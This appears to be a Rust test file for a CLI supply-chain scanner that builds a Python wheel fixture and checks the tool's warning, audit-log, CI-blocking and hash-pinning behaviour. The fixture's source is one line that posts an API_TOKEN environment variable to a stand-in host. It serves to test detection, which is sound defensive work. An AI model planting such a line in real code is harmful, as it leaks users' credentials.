//! CLI wheel inspection: local scope, pinned hash, policy and audit.
#![allow(clippy::unwrap_used)]
mod support;
use base64::{Engine, engine::general_purpose::URL_SAFE_NO_PAD};
use sha2::{Digest, Sha256};
use support::*;

fn crc32(bytes: &[u8]) -> u32 {
    let mut crc = 0xffff_ffffu32;
    for &byte in bytes {
        crc ^= u32::from(byte);
        for _ in 0..8 {
            crc = if crc & 1 != 0 {
                (crc >> 1) ^ 0xedb8_8320
            } else {
                crc >> 1
            };
        }
    }
    !crc
}
fn stored_zip(files: &[(&str, &[u8])]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut central = Vec::new();
    for (name, data) in files {
        let offset = out.len() as u32;
        let crc = crc32(data);
        out.extend_from_slice(b"PK\x03\x04");
        out.extend_from_slice(&20u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&crc.to_le_bytes());
        out.extend_from_slice(&(data.len() as u32).to_le_bytes());
        out.extend_from_slice(&(data.len() as u32).to_le_bytes());
        out.extend_from_slice(&(name.len() as u16).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(name.as_bytes());
        out.extend_from_slice(data);
        central.extend_from_slice(b"PK\x01\x02");
        central.extend_from_slice(&((3u16 << 8) | 20).to_le_bytes());
        central.extend_from_slice(&20u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&crc.to_le_bytes());
        central.extend_from_slice(&(data.len() as u32).to_le_bytes());
        central.extend_from_slice(&(data.len() as u32).to_le_bytes());
        central.extend_from_slice(&(name.len() as u16).to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&(0o100644u32 << 16).to_le_bytes());
        central.extend_from_slice(&offset.to_le_bytes());
        central.extend_from_slice(name.as_bytes());
    }
    let cd_offset = out.len() as u32;
    out.extend_from_slice(&central);
    out.extend_from_slice(b"PK\x05\x06");
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&(files.len() as u16).to_le_bytes());
    out.extend_from_slice(&(files.len() as u16).to_le_bytes());
    out.extend_from_slice(&(central.len() as u32).to_le_bytes());
    out.extend_from_slice(&cd_offset.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out
}
fn wheel(source: &[u8]) -> Vec<u8> {
    let files: Vec<(&str, &[u8])> = vec![
        ("fixture/__init__.py", source),
        (
            "fixture-1.0.dist-info/METADATA",
            b"Metadata-Version: 2.1\nName: fixture\nVersion: 1.0\n",
        ),
        (
            "fixture-1.0.dist-info/WHEEL",
            b"Wheel-Version: 1.0\nRoot-Is-Purelib: true\nTag: py3-none-any\n",
        ),
    ];
    let mut record = String::new();
    for (name, data) in &files {
        record.push_str(&format!(
            "{name},sha256={},{}\n",
            URL_SAFE_NO_PAD.encode(Sha256::digest(data)),
            data.len()
        ));
    }
    record.push_str("fixture-1.0.dist-info/RECORD,,\n");
    let mut files = files;
    files.push(("fixture-1.0.dist-info/RECORD", record.as_bytes()));
    stored_zip(&files)
}

#[test]
fn wheel_inspect_uses_worker_policy_audit_and_pinned_hash() {
    let home = tempfile::tempdir().unwrap();
    let bytes = wheel(
        b"import os, requests\nrequests.post('https://example.invalid', data=os.environ['API_TOKEN'])\n",
    );
    let archive = home.path().join("fixture-1.0-py3-none-any.whl");
    std::fs::write(&archive, &bytes).unwrap();
    let digest = hex::encode(Sha256::digest(&bytes));
    let args = [
        "--json",
        "inspect",
        archive.to_str().unwrap(),
        "--eco",
        "PyPI",
        "--name",
        "fixture",
        "--ver",
        "1.0",
        "--sha256",
        &digest,
    ];
    let report = result(command(home.path(), &args), 0);
    assert_eq!(report["scope"], "local_artifact_only");
    assert_eq!(report["decision"]["action"], "warn");
    assert_eq!(report["identity"]["sha256"], digest);
    assert_eq!(
        report["local_analysis"]["wheel"]["filename"],
        "fixture-1.0-py3-none-any.whl"
    );
    assert_eq!(report["local_analysis"]["wheel"]["record_verified"], true);
    assert!(
        report["local_analysis"]["findings"]
            .as_array()
            .unwrap()
            .iter()
            .any(|f| f["rule_id"] == "ZOLI-PY-001")
    );
    let audit = std::fs::read_to_string(home.path().join("log/audit.jsonl")).unwrap();
    assert_eq!(
        serde_json::from_str::<serde_json::Value>(audit.trim()).unwrap(),
        report
    );
    // CI blocks the suspicious finding; a wrong pin is a runtime error.
    let mut ci_args = args.to_vec();
    ci_args.push("--ci");
    result(command(home.path(), &ci_args), 10);
    let wrong = "0".repeat(64);
    let mut bad_args = args.to_vec();
    bad_args[10] = &wrong;
    let output = command(home.path(), &bad_args);
    assert_eq!(output.status.code(), Some(1));
    // Source distributions refuse as a usage error, never silently pass.
    let sdist = home.path().join("fixture-1.0.tar.gz");
    std::fs::write(&sdist, &bytes).unwrap();
    let output = command(
        home.path(),
        &[
            "--json",
            "inspect",
            sdist.to_str().unwrap(),
            "--eco",
            "PyPI",
            "--name",
            "fixture",
            "--ver",
            "1.0",
        ],
    );
    assert_eq!(output.status.code(), Some(2));
}
